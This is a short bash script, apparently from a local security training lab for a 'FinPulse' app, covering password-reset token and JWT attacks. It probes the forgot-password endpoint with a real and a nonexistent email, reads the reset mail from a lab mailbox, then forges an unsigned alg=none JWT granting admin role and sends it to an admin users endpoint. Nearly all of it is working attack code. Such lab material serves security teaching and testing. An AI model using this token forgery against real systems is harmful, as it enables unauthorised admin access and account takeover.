#!/usr/bin/env bash
# S3 – password reset token and JWT attacks (alg none, weak secret)
# ⚖️ Doar pe medii autorizate – rulează numai împotriva laboratorului FinPulse local.
set -u
source "$(dirname "$0")/../_lib.sh"
lab_reset
show curl -i -s -X POST "$BASE/api/v1/auth/forgot" -H 'Content-Type: application/json' -d '{"email":"alice@alpha.finpulse.test"}'
show curl -i -s -X POST "$BASE/api/v1/auth/forgot" -H 'Content-Type: application/json' -d '{"email":"nobody@alpha.finpulse.test"}'
show curl -s "$BASE/__lab/mailbox?to=alice@alpha.finpulse.test"
EXP=$(( $(date +%s) + 600 ))
HEADER=$(b64url '{"alg":"none","typ":"JWT"}')
PAYLOAD=$(b64url "{\"sub\":\"1003\",\"tid\":\"t-alpha\",\"role\":\"admin\",\"iss\":\"finpulse\",\"aud\":\"finpulse-api\",\"exp\":$EXP}")
NONE_TOKEN="$HEADER.$PAYLOAD."
echo "# forged alg=none token for vera with role=admin: $NONE_TOKEN"
show curl -i -s "$BASE/api/v1/admin/users" -H "Authorization: Bearer $NONE_TOKEN"
